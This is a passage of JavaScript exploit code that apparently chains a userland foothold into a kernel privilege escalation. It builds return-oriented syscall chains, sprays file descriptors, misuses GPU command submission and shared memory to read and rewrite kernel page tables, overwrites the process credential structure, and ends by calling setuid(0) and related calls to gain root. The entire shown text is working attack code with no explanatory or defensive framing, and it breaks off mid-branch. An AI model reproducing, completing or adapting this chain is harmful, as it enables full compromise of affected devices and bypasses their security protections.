  calls.push(p738S(478, [q.xferFd, 0, 0], tag + 'Seek2'));
  calls.push(p738S(3, [q.xferFd, P738_SRC, P738_SZ], tag + 'R'));
}
function p738SyncCalls(t, calls, q) { }

function p738StartWalk(q, label, va) {
  q.walkLabel = label; q.walkVA = va;
  const S = va;
  q.idx = { pml4: Number((S >> 39n) & 0x1ffn), pdpt: Number((S >> 30n) & 0x1ffn), pd: Number((S >> 21n) & 0x1ffn), pt: Number((S >> 12n) & 0x1ffn) };
  q.walkStep = 'pml4e';
  q.dynAddr = BigInt.asUintN(64, q.pml4 + BigInt(q.idx.pml4 * 8));
}
function p738JitEligible(q) {
  return (q.rootOk && q.curProc !== 0n && q.curProc >= 0xffff800000000000n && q.hitFd >= 0 && q.twentyTwo && !q.jitDone);
}
function p738RecordLeaf(q, entry, level, addr, phys) {
  if (q.walkLabel === 'S') {
    q.pteSVal = entry; q.pteSAddr = addr; q.pteSLevel = level; q.physByte = phys;
    q.dmapAlias = BigInt.asUintN(64, q.dmapBase + phys); q.pageOk = true;
    q.walkStep = 'alias_check'; q.dynAddr = q.dmapAlias;
    return;
  }
  if (q.walkLabel === 'alias') {
    q.aliasLeafVal = entry; q.aliasLeafAddr = addr; q.aliasLeafLevel = level; q.aliasLeafPhys = phys;
    p738StartWalk(q, 'ptePage', q.pteSAddr);
    return;
  }
  if (q.walkLabel === 'ptePage') {
    q.ptePageLeafVal = entry; q.ptePageLeafAddr = addr; q.ptePageLevel = level; q.ptePagePhys = phys;
    p738StartWalk(q, 'testVA', q.testVA);
    return;
  }
  if (q.walkLabel === 'testVA') {
    q.testLeafVal = entry; q.testLeafAddr = addr; q.testLevel = level;
    q.testAlias = BigInt.asUintN(64, q.dmapBase + phys);
    q.copyPTEAddr = BigInt.asUintN(64, addr + 0x88n);
    q.dynAddr = q.copyPTEAddr;
    q.walkStep = 'copypte';
    q.phase = 'read_copypte';
    return;
  }
}

function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const q = p738;
  if (R === 0) {
    const plan = [
      p738S(5, [q.gcPath, 2], 'open_gc'),
      p738S(482, [1, P738_SHMT | P738_SHMBIG, 0x180], 'shm'),
      p738S(482, [1, P738_SHMT, 0x180], 'xfer'),
      p738S(482, [1, P738_SHMT | P738_SHMBIG, 0x180], 'shm2'),
      p738S(135, [1, 1, 0, q.sv], 'socketpair'),
      p738S(5, [q.zeroPath, 0], 'open_zero'),
      p738S(97, [17, 3, 0], 'rtm_socket'),
      p738E(),
    ];
    q.ridx = {}; plan.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return plan;
  }
  if (R === 1) {
    if (q.stop) return [p738E()];
    const calls = [];
    calls.push(p738S(105, [q.rtmFd, 0xffff, 0x20, q.opt, 16], 'rtm_sockopt'));
    calls.push(p738S(4, [q.rtmFd, q.msg, 0x1f0], 'rtm_write'));
    calls.push(p738S(240, [q.ts, 0], 'rtm_sleep'));
    calls.push(p738S(29, [q.rtmFd, q.reply, 0x400, 0x80, 0, 0], 'rtm_recv'));
    calls.push(p738S(6, [q.rtmFd], 'rtm_close'));
    calls.push(p738S(480, [q.shmFd, P738_VPLEN], 'truncV'));
    const rawW = [];
    for (let i = 0; i < P738_PAGES; i++) {
      rawW.push(t.pop_rax, 4, t.pop_rdi, q.shmFd, t.pop_rsi, q.pat, t.pop_rdx, P738_SZ, t.syscall_wrapper);
    }
    calls.push({ raw: rawW, tag: 'wAll' });
    calls.push(p738S(480, [q.xferFd, P738_SZ], 'truncXfer'));
    calls.push(p738S(4, [q.xferFd, q.pat, P738_SZ], 'writeXfer'));
    calls.push(p738S(478, [q.xferFd, 0, 0], 'seekXfer0'));
    calls.push(p738S(480, [q.shm2Fd, P738_VPLEN], 'truncShm2'));
    calls.push(p738S(477, [P738_P, P738_VPLEN, P738_PROT_R | P738_PROT_GPU_R, P738_MAP_PRIVATE | P738_MAP_FIXED, q.shmFd, 0], 'mmapP'));
    calls.push(p738S(477, [P738_DST, P738_DST_LEN, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R | P738_PROT_GPU_W, P738_MAP_PRIVATE | P738_MAP_ANON | P738_MAP_FIXED, -1, 0], 'mmapDST'));
    calls.push(p738S(477, [P738_CMD, P738_SZ, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R, P738_MAP_PRIVATE | P738_MAP_ANON | P738_MAP_FIXED, -1, 0], 'mmapCMD'));
    calls.push(p738S(477, [P738_SRC, P738_SRC_LEN, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R | P738_PROT_GPU_W, P738_MAP_PRIVATE | P738_MAP_ANON | P738_MAP_FIXED, -1, 0], 'mmapSRC'));
    calls.push(p738S(3, [q.zeroFd, P738_DST, P738_DST_LEN], 'zeroDST'));
    calls.push(p738S(3, [q.zeroFd, P738_CMD, P738_SZ], 'zeroCMD'));
    calls.push(p738S(3, [q.zeroFd, P738_SRC, P738_SZ], 'zeroSRC'));
    calls.push(p738S(3, [q.zeroFd, P738_COPY, 0x1000], 'zeroCPY'));
    calls.push(p738S(203, [P738_P, P738_VPLEN], 'mlockP'));
    calls.push(p738S(41, [q.zeroFd], 'dupFirst'));
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 150), tag: 'd1' });
    calls.push(p738S(4, [q.sv0, q.pm4, P738_PAGES * 0x1c], 'writeCmdR2'));
    calls.push(p738S(3, [q.sv1, P738_CMD, P738_PAGES * 0x1c], 'readCmdR2'));
    calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBuf], 'submitR2'));
    calls.push(p738S(240, [q.sleep50, 0], 'sleepR2'));
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 2) {
    if (q.stop) return [p738E()];
    const calls = [];
    const rawW2 = [];
    for (let i = 0; i < P738_PAGES; i++) {
      rawW2.push(t.pop_rax, 4, t.pop_rdi, q.shm2Fd, t.pop_rsi, q.pat, t.pop_rdx, P738_SZ, t.syscall_wrapper);
    }
    calls.push({ raw: rawW2, tag: 'wAll2' });
    calls.push(p738S(477, [P738_P2, P738_VPLEN, P738_PROT_R | P738_PROT_GPU_R, P738_MAP_PRIVATE | P738_MAP_FIXED, q.shm2Fd, 0], 'mmapP2'));
    calls.push(p738S(203, [P738_P2, P738_VPLEN], 'mlockP2'));
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 240), tag: 'd2' });
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 3 && R <= 7) {
    if (q.stop) return [p738E()];
    const calls = [];
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 680), tag: 'd' + R });
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 8) {
    if (q.stop) return [p738E()];
    const calls = [];
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 208), tag: 'dPre' });
    calls.push(p738S(41, [q.zeroFd], 'dupPreEnd'));
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 9) {
    if (q.stop) return [p738E()];
    const calls = [];
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 82), tag: 'd9a' });
    calls.push(p738S(74, [P738_P, P738_VPLEN, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R], 'mprotectCOW'));
    calls.push(p738S(74, [P738_P, P738_VPLEN, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R | P738_PROT_GPU_W], 'mprotectGPUW'));
    calls.push(p738S(480, [q.shmFd, 0], 'trunc0'));
    calls.push(p738S(74, [P738_P2, P738_VPLEN, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R], 'mprotectCOW2'));
    calls.push(p738S(74, [P738_P2, P738_VPLEN, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R | P738_PROT_GPU_W], 'mprotectGPUW2'));
    calls.push(p738S(480, [q.shm2Fd, 0], 'trunc2'));
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 598), tag: 'd9b' });
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 10 && R <= 14) {
    if (q.stop) return [p738E()];
    const calls = [];
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 680), tag: 'd' + R });
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 15) {
    if (q.stop) return [p738E()];
    const calls = [];
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 98), tag: 'd15a' });
    calls.push({ raw: p738DupRaw(t, q.zeroFd, 41), tag: 'd15b' });
    calls.push(p738S(41, [q.zeroFd], 'dupEnd'));
    calls.push(p738S(4, [q.sv0, q.pm4, P738_PAGES * 0x1c], 'writeCmdR3'));
    calls.push(p738S(3, [q.sv1, P738_CMD, P738_PAGES * 0x1c], 'readCmdR3'));
    calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBuf], 'submitR3'));
    calls.push(p738S(240, [q.sleep50, 0], 'sleepR3'));
    calls.push(p738S(4, [q.sv0, q.pm4P2, P738_PAGES * 0x1c], 'writeCmdR3b'));
    calls.push(p738S(3, [q.sv1, P738_CMD, P738_PAGES * 0x1c], 'readCmdR3b'));
    calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBuf], 'submitR3b'));
    calls.push(p738S(240, [q.sleep50, 0], 'sleepR3b'));
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 16) {
    if (q.stop || !q.exploitReady) return [p738E()];
    const calls = [];
    calls.push(p738S(478, [q.xferFd, 0, 0], 'seekA'));
    calls.push(p738S(4, [q.xferFd, q.srcBuf, P738_SZ], 'wA'));
    calls.push(p738S(478, [q.xferFd, 0, 0], 'seekA2'));
    calls.push(p738S(3, [q.xferFd, P738_SRC, P738_SZ], 'rA'));
    calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'writeCmdWA'));
    calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'readCmdWA'));
    calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'submitWA'));
    calls.push(p738S(240, [q.sleep50, 0], 'sleepWA'));
    calls.push(p738S(478, [q.xferFd, 0, 0], 'seekB'));
    calls.push(p738S(4, [q.xferFd, q.pat, P738_SZ], 'wB'));
    calls.push(p738S(478, [q.xferFd, 0, 0], 'seekB2'));
    calls.push(p738S(3, [q.xferFd, P738_SRC, P738_SZ], 'rB'));
    calls.push(p738S(4, [q.sv0, q.pm4WB, 0x1c], 'writeCmdWB'));
    calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'readCmdWB'));
    calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'submitWB'));
    calls.push(p738S(240, [q.sleep50, 0], 'sleepWB'));
    for (let i = 0; i < q.candFds.length; i++) {
      calls.push(p738S(92, [q.candFds[i], 3, 0], 'gf' + i));
    }
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 17) {
    if (q.stop || !q.exploitReady) return [p738E()];
    const calls = [];
    if (q.hitFd >= 0 && q.hitFd + 21 <= q.lastDup && q.readSafe && q.twentyTwo) {
      calls.push(p738S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'credLo'));
      calls.push(p738S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'credHi'));
      calls.push(p738S(92, [q.hitFd, 3, 0], 'getflAfter'));
    }
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 18) {
    if (q.stop || !q.exploitReady) return [p738E()];
    const calls = [];
    if (q.credOk && q.hitFd >= 0 && q.hitFd + 21 <= q.lastDup && q.twentyTwo) {
      const cur = read_buffer(q.srcBuf, P738_SZ);
      const np = new Uint8Array(P738_SZ); np.set(cur, 0);
      const cred = q.cred;
      p738PutU64(np, P738_FAKE_OFF + 0x00, BigInt.asUintN(64, cred - 0x8n));
      p738PutU64(np, P738_FAKE_OFF2 + 0x00, BigInt.asUintN(64, (cred + 4n) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF3 + 0x00, BigInt.asUintN(64, (cred + 8n) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF4 + 0x00, BigInt.asUintN(64, (cred + 0xcn) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF5 + 0x00, BigInt.asUintN(64, cred - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF6 + 0x00, BigInt.asUintN(64, cred - 0x10n));
      p738PutU64(np, P738_FAKE_OFF7 + 0x00, BigInt.asUintN(64, (cred + 0x14n) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF11 + 0x00, BigInt.asUintN(64, (cred + 0x5fn) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF12 + 0x00, BigInt.asUintN(64, (cred + 0x60n) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF13 + 0x00, BigInt.asUintN(64, (cred + 0x64n) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF14 + 0x00, BigInt.asUintN(64, (cred - 4n) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF15 + 0x00, BigInt.asUintN(64, (cred + 0x6bn) - 0xbcn));
      p738PutU64(np, P738_FAKE_OFF16 + 0x00, cred);
      p738PutU64(np, P738_FAKE_OFF17 + 0x00, cred + 0x4bn);
      write_buffer(q.srcBuf, np);
      calls.push(p738S(478, [q.xferFd, 0, 0], 'updSeek'));
      calls.push(p738S(4, [q.xferFd, q.srcBuf, P738_SZ], 'updWrite'));
      calls.push(p738S(478, [q.xferFd, 0, 0], 'updSeek2'));
      calls.push(p738S(3, [q.xferFd, P738_SRC, P738_SZ], 'updRead'));
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'updCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'updCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'updSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'updSleep'));
      calls.push(p738S(54, [q.hitFd + 1, 0x4004a101, q.out1], 'rdUid'));
      calls.push(p738S(54, [q.hitFd + 2, 0x4004a101, q.out2], 'rdRuid'));
      calls.push(p738S(54, [q.hitFd + 3, 0x4004a101, q.out3], 'rdSvuid'));
      calls.push(p738S(54, [q.hitFd + 4, 0x4004a101, q.out4], 'rdRef'));
      calls.push(p738S(54, [q.hitFd + 6, 0x4004a101, q.out5], 'rdGid'));
      calls.push(p738S(54, [q.hitFd + 10, 0x4004a101, q.out6], 'rdCrossVal'));
      calls.push(p738S(54, [q.hitFd + 11, 0x4004a101, q.out7], 'rdCapsLo'));
      calls.push(p738S(54, [q.hitFd + 12, 0x4004a101, q.out8], 'rdCapsHi'));
      calls.push(p738S(54, [q.hitFd + 13, 0x4004a101, q.out9], 'rdPreCred'));
      calls.push(p738S(54, [q.hitFd + 14, 0x4004a101, q.out10], 'rdCross67'));
      calls.push(p738S(124, [q.hitFd + 15, 0x48], 'altUid'));
      calls.push(p738S(124, [q.hitFd + 5, 0x48], 'svuid48'));
      calls.push(p738S(124, [q.hitFd + 16, 0x60], 'fchmodCap62'));
      calls.push(p738S(54, [q.hitFd + 12, 0x4004a101, q.out11], 'rdCapsHiSet'));
      calls.push(p738S(124, [q.hitFd, 0], 'fchmodGid'));
      calls.push(p738S(124, [q.hitFd + 5, 0], 'fchmodSvuid'));
      calls.push(p738S(181, [0], 'setgid0'));
      calls.push(p738S(47, [], 'gid1'));
      calls.push(p738S(43, [], 'egid1'));
      calls.push(p738S(183, [0], 'seteuid0'));
      calls.push(p738S(24, [], 'uid1'));
      calls.push(p738S(25, [], 'euid1'));
      calls.push(p738S(23, [0], 'setuid0'));
      calls.push(p738S(24, [], 'uid2'));
      calls.push(p738S(25, [], 'euid2'));
      calls.push(p738S(47, [], 'gid2'));
      calls.push(p738S(43, [], 'egid2'));
    }
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R === 19) {
    q.lastPhase = 'static';
    const calls = [];
    if (q.exploitReady && q.readSafe && q.hitFd >= 0 && q.hitFd + 43 <= q.lastDup && q.twentyTwo) {
      for (let i = 0; i < 14; i++) calls.push(p738S(54, [q.hitFd + 22 + i, 0x4004a101, q.drOut + i * 4], 'sr' + i));
    }
    calls.push(p738E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  if (R >= 20) {
    q.lastPhase = q.phase;
    const calls = [];
    if (q.phase === 'walk') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p738PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'd');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'dCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'dCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'dSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'dSleep'));
      for (let i = 0; i < 4; i++) calls.push(p738S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'dRd' + i));
    } else if (q.phase === 'remap_read') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        p738PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'ra');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'raCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'raCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'raSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'raSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteTest)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteTest >> 32n)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 40, lo, hi], 'raMap'));
      calls.push(p738S(74, [P738_COPY, 0x1000, P738_PROT_R], 'raMp1'));
      calls.push(p738S(478, [q.xferFd, 0, 0], 'raXSeek'));
      calls.push(p738S(4, [q.xferFd, P738_COPY, 0x1000], 'raXW'));
      const olo = Number(BigInt.asUintN(32, q.copyLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.copyLeafVal >> 32n)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 40, olo, ohi], 'raRest'));
      calls.push(p738S(74, [P738_COPY, 0x1000, P738_PROT_R | P738_PROT_W | P738_PROT_GPU_R | P738_PROT_GPU_W], 'raMp2'));
      calls.push(p738S(478, [q.xferFd, 0, 0], 'raYSeek'));
      calls.push(p738S(3, [q.xferFd, q.sPage, 0x1000], 'raYRd'));
    } else if (q.phase === 'vmid_walk') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p738PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'vw');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'vwCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'vwCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'vwSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'vwSleep'));
      for (let i = 0; i < 4; i++) calls.push(p738S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'vwRd' + i));
    } else if (q.phase === 'vmid_patch') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        p738PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.vmidLeafAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'vp');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'vpCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'vpCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'vpSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'vpSleep'));
      const lo = Number(BigInt.asUintN(32, q.vmidNewLeaf)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.vmidNewLeaf >> 32n)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 40, lo, hi], 'vpMap'));
    } else if (q.phase === 'gpu_setpte') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        p738PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'gs');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'gsCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'gsCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'gsSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'gsSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteGpu)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteGpu >> 32n)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 40, lo, hi], 'gsMap'));
    } else if (q.phase === 'gpu_copy') {
      calls.push(p738S(478, [q.xferFd, 0, 0], 'gcXS'));
      calls.push(p738S(4, [q.xferFd, q.sPage, 0x1000], 'gcXW'));
      calls.push(p738S(478, [q.xferFd, 0, 0], 'gcXS2'));
      calls.push(p738S(3, [q.xferFd, P738_SRC, 0x1000], 'gcXR'));
      calls.push(p738S(4, [q.sv0, q.pm4GW, 0x1c], 'gcCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'gcCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'gcSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'gcSleep'));
      const olo = Number(BigInt.asUintN(32, q.vmidLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.vmidLeafVal >> 32n)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 40, olo, ohi], 'gcRest'));
      for (let i = 0; i < 8; i++) calls.push(p738S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'gcRd' + i));
    } else if (q.phase === 'remap_write') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        p738PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.pteSAddr - 0x14n));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      calls.push(p738S(478, [q.xferFd, 0, 0], 'rwS1'));
      calls.push(p738S(4, [q.xferFd, q.sPage, 0x1000], 'rwW1'));
      calls.push(p738S(478, [q.xferFd, 0, 0], 'rwS2'));
      calls.push(p738S(3, [q.xferFd, P738_COPY, 0x1000], 'rwR1'));
      p738PushSrc(q, calls, q.srcBuf, 'rb');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'rbCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'rbCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'rbSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'rbSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteS)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteS >> 32n)) >>> 0;
      calls.push(p738S(123, [q.hitFd + 40, lo, hi], 'rbMap'));
      calls.push(p738S(477, [P738_BIG_VA, P738_BIG_LEN, P738_PROT_R | P738_PROT_W, P738_MAP_PRIVATE | P738_MAP_ANON | P738_MAP_FIXED, -1, 0], 'rbMapBig'));
      calls.push(p738S(3, [q.zeroFd, P738_BIG_VA, P738_BIG_LEN], 'rbThrash'));
      for (let i = 0; i < 8; i++) calls.push(p738S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'rbRd' + i));
    } else if (q.phase === 'thrash_more') {
      calls.push(p738S(3, [q.zeroFd, P738_BIG_VA, P738_BIG_LEN], 'tmThrash'));
      for (let i = 0; i < 8; i++) calls.push(p738S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'tmRd' + i));
    } else if (q.phase === 'write') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        const rows = [q.dmapAlias - 0x14n, q.dmapAlias + 8n - 0x14n, q.dmapAlias + 0x24n - 0x14n, q.dmapAlias + 0x88n - 0x14n];
        for (let i = 0; i < 4; i++) p738PutU64(np, q.slotOffs[40 + i], BigInt.asUintN(64, rows[i]));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'w');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'wCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'wCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'wSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'wSleep'));
      for (let i = 0; i < 4; i++) {
        const v = q.flagsNew[i];
        const lo = Number(BigInt.asUintN(32, v)) >>> 0;
        const hi = Number(BigInt.asUintN(32, v >> 32n)) >>> 0;
        calls.push(p738S(123, [q.hitFd + 40 + i, lo, hi], 'wr' + i));
      }
    } else if (q.phase === 'read_copypte') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        for (let i = 0; i < 4; i++) p738PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.copyPTEAddr + BigInt(i * 4) - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 'cp');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'cpCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'cpCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'cpSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'cpSleep'));
      for (let i = 0; i < 4; i++) calls.push(p738S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'cpRd' + i));
    } else if (q.phase === 'testwrite') {
      try {
        const cur = read_buffer(q.srcBuf, P738_SZ);
        const np = new Uint8Array(P738_SZ); np.set(cur, 0);
        p738PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.testAlias - 0x14n));
        p738PutU64(np, q.slotOffs[39], BigInt.asUintN(64, q.testAlias - 0xbcn));
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p738PushSrc(q, calls, q.srcBuf, 't');
      calls.push(p738S(4, [q.sv0, q.pm4W24, 0x1c], 'tCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'tCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'tSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'tSleep'));
      calls.push(p738S(123, [q.hitFd + 40, 0x11223344, 0x55667788], 'twr'));
      calls.push(p738S(54, [q.hitFd + 39, 0x4004a101, q.drOut], 'trd'));
    } else if (q.phase === 'probe_fds') {
      for (let i = 0; i < 4; i++) calls.push(p738S(92, [q.hitFd + 40 + i, 3, 0], 'pfd' + i));
    } else if (q.phase === 'verify') {
      for (let i = 0; i < 8; i++) calls.push(p738S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'vRd' + i));
      p738PushSrc(q, calls, q.pat, 'r');
      calls.push(p738S(4, [q.sv0, q.pm4WB, 0x1c], 'rCmdW'));
      calls.push(p738S(3, [q.sv1, P738_CMD, 0x1c], 'rCmdR'));
      calls.push(p738S(54, [q.gcFd, P738_GC_SUBMIT, q.submitBufW], 'rSubmit'));
      calls.push(p738S(240, [q.sleep50, 0], 'rSleep'));
      calls.push(p738S(24, [], 'uidR2'));
      calls.push(p738S(25, [], 'euidR2'));
      calls.push(p738S(47, [], 'gidR2'));
      calls.push(p738S(43, [], 'egidR2'));
    } else if (q.phase === 'restore') {
      p738PushSrc(q, calls, q.pat, 'r');
      calls.push(p738S(4, [q.sv0, q.pm4WB, 0x1c], 'rCmdW'));
